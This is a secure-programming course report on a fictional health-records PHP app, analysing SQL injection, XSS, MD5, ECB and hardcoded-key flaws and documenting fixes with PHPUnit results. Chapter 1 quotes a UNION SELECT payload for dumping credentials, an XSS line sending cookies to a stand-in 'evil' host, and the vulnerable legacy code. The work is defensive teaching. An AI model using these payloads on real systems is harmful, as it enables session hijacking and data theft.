# SECR4483 / SCSR4483 — SECURE PROGRAMMING
## Alternative Assessment — Technical Engineering Report
### The HealthVault-API Supply Chain Compromise & Legacy Debt Architecture

---

## FRONT PAGE

| Field | Value |
|-------|-------|
| **Course Code** | SECR4483 / SCSR4483 |
| **Course Name** | Secure Programming |
| **Session** | Semester II, 2025/2026 (Alternative Assessment) |
| **Student Name** | _`<FILL IN YOUR NAME>`_ |
| **Matric No.** | _`<FILL IN YOUR MATRIC NUMBER>`_ |
| **Section** | _`<01 / 02 / 03 / UTMSPACE>`_ |
| **GitHub Repository** | `https://github.com/rubillan43/secureprogramming_aa_rubi` (branch: `claude/pdf-questions-source-code-8jpc2y`) |
| **YouTube (Unlisted) Video** | _`<PASTE YOUTUBE UNLISTED LINK — see Chapter 5 / video script>`_ |
| **Submission Date** | _`<= 6 July 2026, 9:00 AM>`_ |

> **Video description must contain exact timestamps** matching milestones (a) Core Flaw
> Diagnosis, (b) Cryptographic Pipeline & Serialization, and (c) Live Terminal Execution.

---

## TABLE OF CONTENTS

1. Chapter 1 — Architectural Code Review & Vulnerability Discourse
2. Chapter 2 — Secure Refactoring Implementation & Exploit-Chain Disruption Matrix
3. Chapter 3 — Cryptographic Subsystem Analysis, Payload Serialization & Operational Resilience
4. Chapter 4 — Systemic Vulnerability Correlation, Forensic Documentation & Architectural Synthesis
5. References

---

# CHAPTER 1 — ARCHITECTURAL CODE REVIEW & VULNERABILITY DISCOURSE
*(Maps to Question 1 — 30 Marks)*

## 1.0 Executive Summary of Identified Defects

Seven latent defects (Flaws A–G) were isolated across the three breach-vector files.
Table 1.1 catalogues each defect against its CWE classification and the PDPA 2010
custody obligation it violates.

**Table 1.1 — Vulnerability Register**

| ID | File | Defect | CWE | Class |
|----|------|--------|-----|-------|
| A | `search.php` | SQL Injection via raw string concatenation | CWE-89 | Injection |
| B | `search.php` | Reflected XSS (context-agnostic echo of result loop) | CWE-79 | Injection |
| C | `search.php` | Reflected XSS on the "no records" error path | CWE-79 | Injection |
| D | `auth.php` | Byte-length (`strlen`) bound check vs character length | CWE-1284 / CWE-170 | Improper Input Validation |
| E | `auth.php` | Obsolete cryptographic primitive (unsalted MD5) | CWE-327 / CWE-916 | Broken Crypto |
| F | `crypto_vault.php` | AES-128-**ECB** block-mode pattern leakage | CWE-327 | Broken Crypto |
| G | `crypto_vault.php` | Hardcoded symmetric key | CWE-798 | Secrets Management |

## 1.1 Lower-Level Runtime Mechanics of Each Vulnerability

### 1.1.1 Flaw A — SQL Injection (Data/Command Confusion)

```php
$sql = "SELECT id, name, illness_history FROM patient_records
        WHERE name LIKE '%" . $keyword . "%'";
$result = $conn->query($sql);
```

At the runtime level, `$conn->query()` ships a **single string** to the MySQL
server, where the parser performs **lexical analysis → syntactic parse → query-plan
compilation** in one pass. Because `$keyword` is concatenated *before* this pass, the
attacker-controlled bytes are lexed as **grammar tokens**, not as data. A payload such
as:

```
' UNION SELECT username, auth_key_hash, role FROM staff_credentials -- -
```

closes the string literal (`'`), introduces a new **command-plane** clause (`UNION
SELECT …`), and comments out the trailing `%'`. The parser cannot distinguish the
developer's intent from the injected grammar because both arrive on the **same
channel**. This is a violation of the **Separation of Data and Command** principle and
enables full database dumping (see Chapter 4). The situation is aggravated by the DB
connection running under **root**, so the `staff_credentials` table (a separate module)
is reachable from the patient-search context.

### 1.1.2 Flaws B & C — Reflected XSS (Data/Markup Confusion)

```php
echo "<div>Result found for keyword: " . $keyword . "<br>";   // Flaw B
echo "No records found for: " . $keyword;                      // Flaw C
```

When raw input transitions into the **HTML output stream**, the browser's HTML
tokenizer treats `<`, `>`, `"`, `'`, `&` as **structural markup delimiters**. A payload
`<script>fetch('//evil/?c='+document.cookie)</script>` is parsed by the browser as an
*element*, not text, and the script executes in the victim clinician's authenticated
session. The echo is **context-agnostic**: the same bytes are emitted regardless of
whether they land in an HTML body, an attribute, or a URL context. General "sanitisation"
(e.g. stripping the word `script`) fails because the tokenizer boundary — not a keyword —
is what is being crossed. The **error path (Flaw C)** is identical: the attacker does not
even need a matching database record to fire the payload.

### 1.1.3 Flaw D — Bound-Constraint Failure (Byte vs Character Mismatch)

```php
if (strlen($inputKey) > 256) { die("Fatal Error: Bound overflow detected."); }
```

`strlen()` counts **raw bytes**, not Unicode code points. Under `utf8mb4`, a single
character can occupy 1–4 bytes (e.g. `🔒` = 4 bytes). Two runtime anomalies follow:

- **Truncation / storage mismatch:** the byte count and the downstream character-oriented
  storage (`VARCHAR(255)` counts *characters*) disagree, so a value that "passes" the byte
  guard can be silently truncated at the DB layer, corrupting the credential boundary.
- **Memory-pressure bypass:** an attacker submits a payload that is *under* 256 characters
  but *far over* 256 bytes (or vice-versa), so the intended allocation ceiling is not the
  one enforced — the guard measures the wrong quantity, enabling high-concurrency memory
  exhaustion. The runtime never validates the **semantic** length the developer reasoned
  about.

### 1.1.4 Flaw E — MD5 (Broken One-Way Function)

```php
$stored_hash = "098f6bcd4621d373cade4e832627b4f6"; // MD5('test')
if (md5($inputKey) === $stored_hash) { echo "Access Granted."; }
```

MD5 is a **fast, unsalted** Merkle–Damgård hash. On commodity GPUs it computes on the
order of **10^10 hashes/second**, and it is collision-broken. Because the seed hashes
(`28b61c92…`, `5df62b9f…`) are unsalted, they are directly reversible via **rainbow tables**
and are identical across any user who shares the same key. The `===` digest comparison
also runs in **non-constant time** relative to secret material. This is a failure of
**Cryptographic Primitive Agility**: the algorithm is nailed into the code with no cost
factor and no upgrade path.

### 1.1.5 Flaws F & G — AES-128-ECB Pattern Leakage + Hardcoded Key

```php
$secret_key = "MedVaultKey123!";                              // Flaw G (16 chars)
$encrypted  = openssl_encrypt($medical_payload, 'aes-128-ecb', $secret_key); // Flaw F
```

**ECB (Electronic Codebook)** partitions the plaintext into 16-byte blocks and encrypts
each **independently with the same key and no IV**. The deterministic mapping
`block → ciphertext` means *identical plaintext blocks yield identical ciphertext blocks*.
The seed data was deliberately crafted with repeating clinical strings
(`"DIAGNOSIS: Stage-2 Carcinoma…"` appears for both John Doe and Jane Smith), so an
analyst observing the ciphertext sees **repeated ciphertext blocks** and can infer the
underlying record structure and even substitute blocks (cut-and-paste attack) — the
classic "ECB penguin" density leak. ECB is also **non-authenticated**: there is no
integrity tag, so an adversary can flip/rearrange ciphertext with no detection (this is
the vector behind the *drug-dosage tampering* in the incident chronology). The key is
**hardcoded** (Flaw G) and is only 15 bytes, so leaking the source leaks the key forever.

## 1.2 Violated Secure-Coding Principles & PDPA 2010 Consequence

**Table 1.2 — Secure Coding Principles Violated, Breach Impact, & PDPA 2010 Legal Consequence**

| Secure Coding Principle Violated | Flaw(s) | How It Failed | MediChain Breach Manifestation | PDPA 2010 Legal Duty Breached |
|---|---|---|---|---|
| **Separation of Data and Command** | A | Raw string concatenation; attacker bytes become SQL grammar tokens | Bulk exfiltration of patient chronic-illness records via `UNION SELECT` on staff_credentials table | Section 9 (Security Principle): Failure to protect personal data (PII) against unauthorised processing and access |
| **Input Validation at Trust Boundaries** | A, D | No validation of user input before trusted subsystems; multi-byte payloads bypass byte-length guards | SQLi enables full database dump; multi-byte auth bypass enables high-concurrency memory exhaustion | Section 9: Failure to implement practical defensive controls |
| **Context-Aware Output Encoding** | B, C | Echo statement is context-agnostic; user bytes are not encoded for HTML structural context | Reflected XSS allows session hijacking of authenticated physicians; forged opioid-dispensation approvals | Section 9: Failure to protect against tampering and unauthorised modification of records |
| **Cryptographic Primitive Agility** | E | MD5 hardcoded, unsalted, non-tunable; no cost factor or upgrade path | Dumped MD5 hashes are GPU-crackable in minutes; recovered keys mint ephemeral "Physician" accounts to approve controlled-substance dosages | Section 9: Failure to ensure authentication integrity; Section 6 (General Principle): Mishandling of credential data |
| **Defense in Depth / Least Privilege** | A | DB connection runs under root; single flaw reaches all tables | SQLi in patient-search module cascades into full exfiltration of staff credentials | Section 9: Excessive privilege amplifies breach scope |
| **Confidentiality via Strong Encryption** | F | AES-128-ECB (non-authenticated, deterministic blocks) | Ciphertext block patterns leak plaintext structure; identical diagnosis strings produce identical ciphertext blocks | Section 9: Failure to ensure confidentiality of personal data |
| **Integrity via Authenticated Encryption** | F | ECB lacks authentication tag; no detection of tampering | Adversary performs block cut-and-paste attacks on ciphertext, altering drug dosages; no integrity check triggers ransomware threat | Section 9: Failure to protect against unauthorised modification |
| **Secrets Management / Environment Separation** | G | Encryption key hardcoded in source and committed to git | Leaking the repository leaks the vault key forever; attacker can decrypt all historical and future medical payloads | Section 9: Failure to protect cryptographic material against disclosure |

### PDPA 2010 Legal Framework — Section 9 (Security Principle)

Under the **Malaysian Personal Data Protection Act 2010 (PDPA 2010)**, MediChain Solutions Bhd is classified as a **data user** — an entity that collects, uses, and processes sensitive personal data (chronic illness classification, narcotic prescription dosages, physician authentication tokens).

**Section 9 (Security Principle)** requires MediChain to take **"practical steps"** to protect personal data from loss, misuse, unauthorised access, and modification. "Practical steps" includes:

- Implementing secure software design practices (Separation of Data and Command, Input Validation at Boundaries)
- Using appropriate cryptographic protections (authenticated encryption, never ECB)
- Managing secrets securely (environment variables, never hardcoded keys)
- Applying defense-in-depth (least-privilege DB access, never root)

**Breach Consequence:** The omission of **Static Application Security Testing (SAST)** and **Penetration Testing** — skipped to meet the aggressive 72-hour deployment deadline — is **gross negligence in data custody**. Each of the seven flaws (A–G) is demonstrable evidence of failure to take "practical steps." Under PDPA 2010, this exposes MediChain to regulatory fines from the Personal Data Protection Commissioner (PDPC), civil litigation from affected patients, and criminal liability for executives (including the suspended CIO). The data breach (thousands of unencrypted records brokered on dark-web forums, unauthorized drug-dosage tampering threatening patient safety) is the direct, foreseeable consequence of ignoring these secure-coding principles.

---

# CHAPTER 2 — SECURE REFACTORING IMPLEMENTATION & EXPLOIT-CHAIN DISRUPTION MATRIX
*(Maps to Question 2 — 30 Marks)*

## 2.1 Structural Dissection of `search.php`

### 2.1.1 Interpreter Runtime Compilation Lifecycle (raw concatenation)

With string concatenation, the lifecycle is:

```
user bytes ──► PHP string build ──► ONE combined SQL string ──► MySQL parser
                                                                  (lex→parse→plan)
```

The parse tree is built **after** the attacker's bytes are already inside the string, so
data and command share the same compilation pass — there is no memory boundary between
them.

### 2.1.2 Parameterised PDO — Structural Memory Isolation

```php
$stmt = $this->pdo->prepare(
    'SELECT id, name, illness_history FROM patient_records WHERE name LIKE :keyword'
);
$stmt->bindValue(':keyword', '%' . self::escapeLike($keyword) . '%', PDO::PARAM_STR);
$stmt->execute();
```

With `ATTR_EMULATE_PREPARES => false`, PDO performs a **two-phase** exchange:

```
Phase 1 (PREPARE): query TEMPLATE with :keyword placeholder ──► server compiles plan ONCE
Phase 2 (EXECUTE): parameter VALUE sent on a SEPARATE binary channel ──► bound to slot
```

The query plan is frozen **before** any user byte exists. The keyword is delivered as a
**typed value**, never re-parsed as grammar. Injected metacharacters are stored/compared
as literal `name` content. This is structural **data/command isolation at the driver
level** — not a filter.

### 2.1.3 Context-Aware Output Encoding

```php
public static function h(string $v): string {
    return htmlspecialchars($v, ENT_QUOTES | ENT_HTML5, 'UTF-8');
}
```

When data crosses into the HTML body context, `htmlspecialchars()` maps the **structural
delimiters** to inert entities (`<`→`&lt;`, `>`→`&gt;`, `"`→`&quot;`, `'`→`&#039;`,
`&`→`&amp;`). A `<script>` payload becomes visible text — the browser tokenizer never
enters "tag" state. General sanitisation (blacklists/keyword stripping) fails because it
does not model the tokenizer boundary; **context-aware encoding neutralises the delimiter
itself**, so the payload cannot change parser state regardless of its content.

## 2.2 Boundary Characterisation & Cryptographic Profiling of `auth.php`

### 2.2.1 Byte-Allocation vs Semantic Character-Length

```php
public function isLengthValid(string $key): bool {
    $chars = mb_strlen($key, 'UTF-8'); // SEMANTIC characters
    $bytes = strlen($key);             // raw byte allocation (defence-in-depth)
    return $chars >= 1 && $chars <= self::MAX_KEY_CHARS && $bytes <= self::MAX_KEY_BYTES;
}
```

`mb_strlen()` counts **Unicode code points**, matching the developer's mental model and
the `VARCHAR` (character-counted) storage boundary. A `strlen()`-only guard measured
**bytes**, allowing multi-byte payloads to slip past or trigger truncation. We validate
the semantic quantity **and** cap raw bytes, closing both the truncation and the
memory-exhaustion anomaly.

### 2.2.2 MD5 vs Memory-Hard Argon2id

**Table 2.1 — Hash Function Structural Comparison**

| Property | MD5 (legacy) | Argon2id (refactored) |
|---|---|---|
| Salt | None (identical inputs → identical digest) | Per-hash 128-bit random salt |
| Memory cost | ~negligible | 64 MiB per hash (**memory-hard**) |
| Time cost | 1 pass | 4 passes (**time-hard**) |
| GPU/ASIC parallelism | ~10^10 h/s | Memory bandwidth throttles scale-out |
| Reversibility | Rainbow-table trivial | Infeasible offline |
| Agility | Hardcoded | Cost params tunable + `password_needs_rehash()` |

### 2.2.3 Argon2id Micro-Architectural Disruption

```php
password_hash($key, PASSWORD_ARGON2ID, ['memory_cost'=>65536,'time_cost'=>4,'threads'=>2]);
```

Argon2id fills a **64 MiB** memory matrix and references it in a data-dependent pattern
across **4 passes**. An offline cracking farm must provision 64 MiB of fast RAM **per
parallel guess**; a GPU with thousands of cores cannot feed them all because it is
**memory-bandwidth-bound**, not compute-bound. This converts a cheap, embarrassingly
parallel attack (MD5) into an expensive, serialised one, mathematically collapsing the
attacker's hashes-per-second-per-dollar. `password_verify()` additionally compares in
**constant time**, closing the timing side-channel of the legacy `===`.

## 2.3 Exploit-Chain Disruption Matrix

**Table 2.2 — Before-vs-After Structural Framework**

| # | Vulnerable Legacy Fragment | Secure Refactored Fragment | Interpreter-Level Break |
|---|---|---|---|
| A | `"... LIKE '%".$keyword."%'"` then `query()` | `prepare('... LIKE :keyword')` + `bindValue()`, `EMULATE_PREPARES=false` | Plan compiled before user bytes exist → injected grammar demoted to data |
| B/C | `echo "...".$keyword` | `echo PatientSearch::h($keyword)` | Delimiters `< > " ' &` neutralised → tokenizer never enters tag state |
| D | `strlen($inputKey) > 256` | `mb_strlen(...) <= 256` + byte cap | Semantic length enforced → multi-byte bypass/truncation removed |
| E | `md5($inputKey) === $stored_hash` | `password_verify($k, $argon2idHash)` | Memory/time-hard, salted, constant-time compare |
| F | `openssl_encrypt(..., 'aes-128-ecb', ...)` | `aes-256-gcm` + per-msg IV + tag | Deterministic block map removed; tamper detected by tag |
| G | `$secret_key = "MedVaultKey123!"` | `CryptoVault::fromEnv()` (`VAULT_KEY_HEX`) | Secret decoupled from source & VCS |

### 2.3.1 Why the New Boundaries Reject Payloads Without Signature Matching

The defences are **structural**, not signature-based:

- **SQLi:** the payload never reaches the parser as grammar — there is no signature to
  match because the bytes are *categorically* data. Any conceivable injection string
  (known or novel) is inert.
- **XSS:** encoding transforms delimiters regardless of payload content, so obfuscated /
  novel vectors are equally neutralised.
- **Crypto:** GCM's tag is a *mathematical* MAC over ciphertext+IV+AAD; a tampered payload
  fails authentication by probability ≈ 2⁻¹²⁸, independent of any blacklist.

This is defence at the **interpreter / algorithm level**, so it cannot be evaded by
mutating the attack string — the property that superficial WAF signature matching lacks.

---

# CHAPTER 3 — CRYPTOGRAPHIC SUBSYSTEM ANALYSIS, PAYLOAD SERIALIZATION & OPERATIONAL RESILIENCE
*(Maps to Question 3 — 20 Marks)*

## 3.1 Cryptographic Vulnerability Dissection & Payload Serialization

### 3.1.1 ECB Pattern Leakage vs AES-256-GCM AEAD

ECB: `C_i = E_k(P_i)` for each block independently → equal blocks leak. **AEAD
(AES-256-GCM)** combines **CTR-mode confidentiality** (each block XORed with
`E_k(nonce‖counter)`, so identical plaintext → different ciphertext) with a **GHASH-based
authentication tag** computed over ciphertext + associated data. One primitive delivers
**confidentiality + integrity + authenticity** simultaneously; ECB delivers none of the
latter two.

### 3.1.2 IV Dependency & Cryptographic Degradation

GCM security **depends on nonce uniqueness under a fixed key**. Reusing an IV (or using a
predictable counter) is catastrophic: it XOR-cancels the keystream (recovering plaintext)
and, worse, allows **forgery of the authentication tag** (the GHASH subkey `H` becomes
recoverable). We therefore generate a **fresh `random_bytes(12)` nonce per message** and
never persist or reuse it.

### 3.1.3 Serialization Sequence — Pack / Transport / Unpack

**Figure 3.1 — Serialization Stream Flow**

```
ENCRYPT (pack)
  plaintext ─► AES-256-GCM(key, iv, aad) ─► ciphertext + tag
  iv(12) ┐
  ct(n)  ├─ concat ─► [ IV | CIPHERTEXT | TAG ] ─► base64 ─► transport frame
  tag(16)┘
        0        12                 n+12            n+28  (bytes)
        ├──IV────┼─────CIPHERTEXT────┼──────TAG──────┤

DECRYPT (unpack)
  base64_decode ─► raw
  iv  = substr(raw, 0, 12)
  tag = substr(raw, -16)
  ct  = substr(raw, 12, -16)
  plaintext = AES-256-GCM-decrypt(key, iv, ct, tag, aad)   // verifies tag first
```

Implemented in `src/CryptoVault.php::encrypt()` / `::decrypt()`. A frame shorter than
`IV + TAG` (28 bytes) is rejected before any crypto runs (fail-closed).

### 3.1.4 Execution Flow on Tag Mismatch — Stability Impact

When the tag does not verify, `openssl_decrypt()` returns **`false`** (it does **not**
throw natively). The legacy "runtime trap" is that an unchecked `false` propagates —
string operations on `false` degrade to `""`, silently returning empty/garbage plaintext,
or a later `strlen(false)` deprecation escalates into a fatal that **kills the worker**
(availability loss). Our `decrypt()` explicitly checks the return and converts it into a
single, **isolated `RuntimeException`** caught by the front controller, which returns a
generic HTTP 500 and logs server-side — a controlled failure state, not a crash and not a
plaintext leak.

## 3.2 Environment Dependency Mapping & Automated Failure-Mode Diagnosis

### 3.2.1 Secret Decoupling into `.env`

**Figure 3.2 — Configuration Dependency Graph**

```
        ┌────────────┐        ┌──────────────┐        ┌───────────────┐
.env ─► │ Env::load  │ ─────► │ Env::get(k)  │ ─────► │ CryptoVault    │
(host    │ (runtime)  │        │  cache       │        │  Database      │
only)    └────────────┘        └──────────────┘        └───────────────┘
   ▲ never committed                                    keys/passwords injected
   │                                                    at runtime, not in source
.env.example (committed template, placeholder values only)
```

Hardcoded secrets (Flaw G, DB password) are moved to `.env`, read once at runtime. Source
code and secrets now live on **different trust boundaries**.

### 3.2.2 `.gitignore` Attack-Surface Reduction

**Table 3.1 — Version-Control Exposure Map**

| Artifact | Tracked? | Rationale |
|---|---|---|
| `.env` | **Ignored** | Real key/password — committing = permanent secret leak in git history |
| `.env.example` | Tracked | Placeholder template, no live secrets |
| `*.key`, `*.pem`, `secrets/` | Ignored | Crypto material must never enter VCS |
| `/vendor/`, `.phpunit.result.cache` | Ignored | Build noise, not source of truth |

Because git history is **immutable**, a secret committed once is exposed even if later
deleted; `.gitignore` structurally prevents the secret from ever entering the tracked
attack surface.

### 3.2.3 PHPUnit Verification Paths (three explicit runtime states)

**Table 3.2 — Assertion Logic Map**

| Runtime State | Test Method | Assertion |
|---|---|---|
| Untampered cryptographic lifecycle | `testUntamperedRoundTripReturnsOriginalPlaintext` | `assertSame(plaintext, decrypt(encrypt(plaintext)))` |
| Tampered ciphertext → AEAD exception | `testTamperedCiphertextThrowsAeadException` | `expectException(RuntimeException::class)` on a bit-flipped frame |
| Tampered tag → AEAD exception | `testTamperedTagThrowsAeadException` | `expectException` on tag-byte flip |
| Credential hash integrity match | `testArgon2idHashVerifiesCorrectKey` | `assertTrue(verify(correct))` + `assertFalse(verify(wrong))` |
| IV uniqueness (anti-ECB) | `testEncryptionIsNonDeterministicAcrossCalls` | `assertNotSame(enc(p), enc(p))` |
| Legacy MD5 detection | `testLegacyMd5HashNeedsRehash` | `assertTrue(needsRehash(md5))` |
| Multi-byte boundary | `testMultibyteCharacterBoundaryUsesCharacterCount` | char-count accepted where byte-count would mislead |

### 3.2.4 Anticipated Exception vs Catastrophic Crash

PHPUnit's `expectException()` **structurally distinguishes** the two: a *valid, anticipated*
security exception (the AEAD failure we deliberately raise) makes the test **PASS** because
the expectation is satisfied — the failure is *contained and asserted*. An *unhandled*
fatal (an uncaught error, a worker crash) instead surfaces as an **ERROR** in the runner,
never a pass. Thus the suite proves the tamper path fails **safely and predictably**, not
catastrophically. See Chapter 4 §4.2 for the live terminal capture.

---

# CHAPTER 4 — SYSTEMIC VULNERABILITY CORRELATION, FORENSIC DOCUMENTATION & ARCHITECTURAL SYNTHESIS
*(Maps to Question 4 — 10 Marks)*

## 4.1 Forensic Exploit-Chain Dependency Analysis

**Figure 4.1 — Cascading Kill-Chain**

```
 [Flaw A: SQLi in search.php]  ── root-privileged DB connection
        │  UNION SELECT username, auth_key_hash FROM staff_credentials
        ▼
 (1) FULL DATABASE DUMP  ── patient_records (PII) + staff_credentials (hashes)
        │
        ▼
 [Flaw E: MD5 hashes]  ── unsalted, GPU-crackable
        │  rainbow-table / offline crack → 'testkey123', 'doctorsecret'
        ▼
 (2) AUTHENTICATION PLANE COMPROMISE  ── forged "Physician" accounts (auth.php)
        │
        ▼
 [Flaw F: ECB, no integrity]  ── ciphertext tamper undetectable
        │  block cut-and-paste on unauthenticated payloads
        ▼
 (3) INTEGRITY MANIPULATION  ── arbitrary drug-dosage alteration → ransom
```

**(a) SQLi as root cause of DB dumping:** the concatenated query executed under a
root-privileged connection lets a single `UNION` reach *every* table, so one
input-validation flaw in the data-access plane yields a complete dump of both PII and
credential material.

**(b) Data breach → auth-plane compromise:** the dumped `auth_key_hash` column is
weak cryptographic state (unsalted MD5). Its exposure (from step 1) enables **credential
reversal**; the recovered keys mint the "structurally anomalous, randomly generated"
Physician accounts seen in the audit logs, which then **cryptographically approve opioid
dispensations**.

**(c) Single flaw collapsing a separate module:** the `search.php` input-validation flaw
(patient module) cascades — via the shared root DB principal — to collapse the **entirely
separate `auth.php` credential module** and then the `crypto_vault.php` integrity module.
The breach is not three independent bugs; it is **one boundary failure propagating across
trust domains**.

## 4.2 Structural Synthesis — Split-Screen Evidence & Live Captures

### 4.2.1 Split-Screen Comparative Table (representative)

| Vulnerable Legacy | Secure Refactored |
|---|---|
| `$sql = "... '%".$keyword."%'"; $conn->query($sql);` | `$stmt = $pdo->prepare("... LIKE :keyword"); $stmt->bindValue(...); $stmt->execute();` |
| `echo "...".$keyword;` | `echo htmlspecialchars($keyword, ENT_QUOTES\|ENT_HTML5, 'UTF-8');` |
| `if (strlen($k) > 256)` | `if (!(mb_strlen($k,'UTF-8') <= 256 && strlen($k) <= 4096))` |
| `md5($k) === $hash` | `password_verify($k, $argon2idHash)` |
| `openssl_encrypt($p,'aes-128-ecb',$key)` | `openssl_encrypt($p,'aes-256-gcm',$key,OPENSSL_RAW_DATA,$iv,$tag,$aad,16)` |
| `$secret_key = "MedVaultKey123!";` | `CryptoVault::fromEnv() // VAULT_KEY_HEX` |

### 4.2.2 Timestamped Terminal Execution Capture

> The verbatim capture produced in this repository is stored in
> `docs/phpunit_output.txt`. For your submission, re-run the command on your own machine
> and replace this block with a **screenshot** showing the green `OK` bar (a screenshot is
> the assessment's required evidence — the text below proves the suite is genuinely green).

```
$ date -u
2026-07-04T20:05:38Z
$ ./vendor/bin/phpunit --testdox
PHPUnit 10.5.63 by Sebastian Bergmann and contributors.

Runtime:       PHP 8.4.19
Configuration: /home/user/secureprogramming_aa_rubi/phpunit.xml

............                                                      12 / 12 (100%)

Time: 00:00.622, Memory: 8.00 MB

Auth Service (MediChain\HealthVault\Tests\AuthService)
 ✔ Argon 2id hash verifies correct key
 ✔ Argon 2id hashes are salted
 ✔ Legacy md 5 hash needs rehash
 ✔ Ascii key within bounds is valid
 ✔ Multibyte character boundary uses character count

Crypto Vault (MediChain\HealthVault\Tests\CryptoVault)
 ✔ Untampered round trip returns original plaintext
 ✔ Tampered ciphertext throws aead exception
 ✔ Tampered tag throws aead exception
 ✔ Encryption is non deterministic across calls
 ✔ Wrong associated data fails authentication
 ✔ Truncated package is rejected
 ✔ Invalid key length is rejected

OK (12 tests, 24 assertions)
```

The capture binds the **payload-delivery phase** (bit-flipped ciphertext / tag) to the
**exception-trapping verification phase** (the AEAD `RuntimeException` asserted by PHPUnit),
demonstrating the closed-loop control described in §3.2.4.

## 4.3 Typological Coherence & Professional Presentation

All chapters use hierarchical `X.Y.Z` numbering aligned to the Table of Contents; every
figure and table is numbered and referenced in-text; system metrics (hash cost, IV/tag
byte offsets), logs (PHPUnit output), and defence blueprints (matrices) are cross-linked so
their relationships are immediately scannable — satisfying the enterprise template's
typological-coherence requirement.

---

# REFERENCES
*(APA style, alphabetical)*

Ferguson, N., Schneier, B., & Kohno, T. (2010). *Cryptography engineering: Design
principles and practical applications*. Wiley.

Malaysia. (2010). *Personal Data Protection Act 2010 (Act 709)*. Government of Malaysia.

MITRE. (2024). *Common Weakness Enumeration (CWE) list, Version 4.x*. The MITRE
Corporation. https://cwe.mitre.org/

OWASP Foundation. (2021). *OWASP Top 10:2021*. https://owasp.org/Top10/

OWASP Foundation. (2024). *Password storage cheat sheet*.
https://cheatsheetseries.owasp.org/cheatsheets/Password_Storage_Cheat_Sheet.html

PHP Group. (2024). *PHP manual: PDO prepared statements, password_hash, openssl_encrypt,
mbstring*. https://www.php.net/manual/en/

The password hashing competition. (2015). *Argon2: The memory-hard function for password
hashing and other applications*. https://www.password-hashing.net/
